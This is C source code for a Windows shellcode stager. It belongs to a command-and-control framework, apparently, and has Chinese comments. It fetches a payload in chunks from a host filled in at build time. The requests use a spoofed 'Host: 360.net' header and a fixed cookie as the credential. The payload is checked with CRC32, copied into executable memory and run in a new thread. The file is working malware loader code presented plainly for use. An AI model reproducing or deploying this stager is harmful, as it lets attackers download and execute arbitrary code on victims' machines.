#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <winsock2.h>
#include <windows.h>

#pragma comment(lib, "ws2_32.lib")

// 编译期由 builder 替换的占位符：
//   IPSTRING / PORTSTRING —— 文件节点数据面地址
//   ROUTESTRING           —— 文件节点的 RAPI[5] 分段拉取路由（含 /api/v1 前缀）
//
// 全量载荷只从文件节点的 RAPI[5] 随机路由分段拉取；文件节点不提供任何固定路径的
// 免凭据下载入口（旧的固定入口已删除），拉取失败即退出、绝不执行任何字节。
#define STAGE_PATH "ROUTESTRING"
#define STAGE_CHUNK (512 * 1024)
#define STAGE_MAX (64 * 1024 * 1024)
#define STAGE_RESP_MAX (8 * 1024 * 1024)
#define IO_TIMEOUT_MS 10000
#define MAX_RETRY 5

static unsigned int crc_table[256];
static int crc_ready = 0;

// 标准 CRC32（IEEE 802.3，多项式 0xEDB88320，init/xorout 0xFFFFFFFF）。
static void crc32_init(void) {
    unsigned int c;
    int i, j;
    if (crc_ready) return;
    for (i = 0; i < 256; i++) {
        c = (unsigned int)i;
        for (j = 0; j < 8; j++) {
            if (c & 1) c = 0xEDB88320u ^ (c >> 1);
            else c >>= 1;
        }
        crc_table[i] = c;
    }
    crc_ready = 1;
}

static unsigned int crc32_update(unsigned int crc, const unsigned char *buf, size_t len) {
    size_t i;
    crc32_init();
    crc = crc ^ 0xFFFFFFFFu;
    for (i = 0; i < len; i++) {
        crc = crc_table[(crc ^ buf[i]) & 0xFFu] ^ (crc >> 8);
    }
    return crc ^ 0xFFFFFFFFu;
}

// Execute shellcode
static void execute_shellcode(unsigned char *shellcode, size_t shellcode_len) {
    void *exec_mem = VirtualAlloc(NULL, shellcode_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    HANDLE thread;
    if (exec_mem == NULL) return;
    memcpy(exec_mem, shellcode, shellcode_len);
    thread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)exec_mem, NULL, 0, NULL);
    if (thread == NULL) {
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return;
    }
    WaitForSingleObject(thread, INFINITE);
    CloseHandle(thread);
    VirtualFree(exec_mem, 0, MEM_RELEASE);
}

// 大小写不敏感比较（仅 ASCII header 名）。
static int ci_equal(const char *a, const char *b, size_t n) {
    size_t i;
    for (i = 0; i < n; i++) {
        if (tolower((unsigned char)a[i]) != tolower((unsigned char)b[i])) return 0;
    }
    return 1;
}

// 在头部区域按名字取一个 header 值（返回值是否需要，由调用方判断）。
static int header_value(const char *headers, size_t headers_len, const char *name, char *out, size_t out_size) {
    size_t name_len = strlen(name);
    const char *p = headers;
    const char *end = headers + headers_len;
    while (p < end) {
        const char *line_end = (const char *)memchr(p, '\n', (size_t)(end - p));
        const char *colon;
        if (!line_end) line_end = end;
        colon = (const char *)memchr(p, ':', (size_t)(line_end - p));
        if (colon && (size_t)(colon - p) == name_len && ci_equal(p, name, name_len)) {
            const char *v = colon + 1;
            size_t n;
            while (v < line_end && (*v == ' ' || *v == '\t')) v++;
            n = (size_t)(line_end - v);
            while (n > 0 && (v[n - 1] == '\r' || v[n - 1] == ' ' || v[n - 1] == '\t')) n--;
            if (n >= out_size) n = out_size - 1;
            memcpy(out, v, n);
            out[n] = '\0';
            return 1;
        }
        p = line_end + 1;
    }
    return 0;
}

// 读取一个完整 HTTP 响应直到连接关闭（服务器返回 Connection: close）。
static int recv_http(SOCKET sock, char **out, size_t *out_len, size_t max_cap) {
    size_t cap = 1024 * 1024;
    size_t len = 0;
    char *buf = (char *)malloc(cap + 1);
    if (!buf) return -1;
    for (;;) {
        int n;
        if (len + 8192 > cap) {
            size_t new_cap = cap * 2;
            char *nb;
            if (new_cap > max_cap) new_cap = max_cap;
            if (new_cap <= cap) { free(buf); return -1; }
            nb = (char *)realloc(buf, new_cap + 1);
            if (!nb) { free(buf); return -1; }
            buf = nb;
            cap = new_cap;
        }
        n = recv(sock, buf + len, (int)(cap - len), 0);
        if (n > 0) {
            len += (size_t)n;
            continue;
        }
        if (n == 0) break; // 连接关闭，正常结束
        break;             // 超时或错误：交给上层按 Content-Length 校验后重试
    }
    buf[len] = '\0';
    *out = buf;
    *out_len = len;
    return 0;
}

// 发一个 HTTP GET（stage 分段拉取）并解析响应。
// 返回 0 成功；-1 网络/协议失败；1 表示服务器返回了 HTTP 非 200。
static int http_get(const char *path, long long offset, unsigned int checksum,
                    int max_cap, char **body, size_t *body_len,
                    long long *stage_total, long long *stage_offset, unsigned int *stage_crc,
                    int *has_stage_headers) {
    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in server_addr;
    char request[512];
    char *resp = NULL;
    size_t resp_len = 0;
    char *hdr_end;
    size_t hdr_len;
    int status = 0;
    char value[128];
    long long content_length = -1;

    *body = NULL;
    *body_len = 0;
    *has_stage_headers = 0;

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return -1;

    sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return -1; }

    {
        int timeout = IO_TIMEOUT_MS;
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout, sizeof(timeout));
    }

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(PORTSTRING);
    server_addr.sin_addr.s_addr = inet_addr("IPSTRING");
    if (server_addr.sin_addr.s_addr == INADDR_NONE) {
        closesocket(sock);
        WSACleanup();
        return -1;
    }
    if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) == SOCKET_ERROR) {
        closesocket(sock);
        WSACleanup();
        return -1;
    }

    snprintf(request, sizeof(request),
             "GET %s?offset=%lld&checksum=%08x HTTP/1.1\r\n"
             "Host: 360.net\r\n"
             "Cookie:F92B4EF1-63A9K-4DDE-8015-F7950A1A6E31\r\n"
             "Connection: close\r\n\r\n",
             path, offset, checksum);
    if (send(sock, request, (int)strlen(request), 0) == SOCKET_ERROR) {
        closesocket(sock);
        WSACleanup();
        return -1;
    }

    if (recv_http(sock, &resp, &resp_len, (size_t)max_cap) != 0) {
        closesocket(sock);
        WSACleanup();
        return -1;
    }
    closesocket(sock);
    WSACleanup();

    hdr_end = strstr(resp, "\r\n\r\n");
    if (!hdr_end) { free(resp); return -1; }
    hdr_len = (size_t)(hdr_end - resp);

    if (sscanf(resp, "HTTP/%*d.%*d %d", &status) != 1) { free(resp); return -1; }
    if (status != 200) { free(resp); return 1; }

    if (header_value(resp, hdr_len, "Transfer-Encoding", value, sizeof(value)) &&
        strstr(value, "chunked")) {
        free(resp);
        return -1;
    }
    if (header_value(resp, hdr_len, "Content-Length", value, sizeof(value))) {
        content_length = strtoll(value, NULL, 10);
    }

    {
        const char *body_start = hdr_end + 4;
        size_t n = resp_len - (size_t)(body_start - resp);
        if (content_length >= 0 && (long long)n != content_length) {
            free(resp);
            return -1;
        }
        *body = (char *)malloc(n + 1);
        if (!*body) { free(resp); return -1; }
        memcpy(*body, body_start, n);
        (*body)[n] = '\0';
        *body_len = n;
    }

    if (header_value(resp, hdr_len, "X-Stage-Total", value, sizeof(value))) {
        *stage_total = strtoll(value, NULL, 10);
        *has_stage_headers = 1;
    }
    if (header_value(resp, hdr_len, "X-Stage-Offset", value, sizeof(value))) {
        *stage_offset = strtoll(value, NULL, 10);
    }
    if (header_value(resp, hdr_len, "X-Stage-CRC32", value, sizeof(value))) {
        *stage_crc = (unsigned int)strtoul(value, NULL, 16);
    }

    free(resp);
    return 0;
}

// 分段拉取：多请求 + 增量 CRC32 + 最终 CRC 校验。
// 返回 0 成功；非 0 表示拉取失败——stager 直接退出，不执行任何字节。
static int stage_download(unsigned char **out, size_t *out_len) {
    int restart;
    for (restart = 0; restart < 2; restart++) {
        unsigned int crc = 0;
        unsigned int final_crc = 0;
        long long offset = 0;
        long long total = -1;
        size_t received = 0;
        unsigned char *buf = NULL;

        for (;;) {
            int attempt;
            int ok = 0;
            for (attempt = 0; attempt < MAX_RETRY; attempt++) {
                char *body = NULL;
                size_t body_len = 0;
                long long r_total = 0, r_offset = 0;
                unsigned int r_crc = 0;
                int has = 0;
                int rc = http_get(STAGE_PATH, offset, crc, STAGE_RESP_MAX,
                                  &body, &body_len, &r_total, &r_offset, &r_crc, &has);
                if (rc != 0) {
                    Sleep(1000);
                    continue;
                }
                if (!has) {
                    // 响应不是 stage 分片：目标文件节点未挂载 RAPI[5]，或请求落到了
                    // 伪装页。没有可回退的固定路径，直接失败退出。
                    free(body);
                    free(buf);
                    return 1;
                }
                if (total < 0) {
                    if (r_total <= 0 || r_total > STAGE_MAX) {
                        free(body);
                        free(buf);
                        return 1;
                    }
                    total = r_total;
                    final_crc = r_crc;
                    buf = (unsigned char *)malloc((size_t)total);
                    if (!buf) { free(body); return 1; }
                }
                if (body_len == 0) {
                    free(body);
                    Sleep(1000);
                    continue;
                }
                if ((long long)(received + body_len) > total) {
                    free(body);
                    free(buf);
                    return 1;
                }
                memcpy(buf + received, body, body_len);
                crc = crc32_update(crc, (const unsigned char *)body, body_len);
                received += body_len;
                offset = (long long)received;
                free(body);
                ok = 1;
                break;
            }
            if (!ok) { free(buf); return 1; }
            if ((long long)received >= total) {
                if (crc != final_crc) {
                    free(buf);
                    buf = NULL;
                    break; // 触发一次整链重启
                }
                *out = buf;
                *out_len = (size_t)total;
                return 0;
            }
        }
    }
    return 1;
}

int main(void) {
    unsigned char *shellcode = NULL;
    size_t shellcode_len = 0;

    if (stage_download(&shellcode, &shellcode_len) != 0) {
        return EXIT_FAILURE;
    }
    execute_shellcode(shellcode, shellcode_len);
    free(shellcode);
    return EXIT_SUCCESS;
}
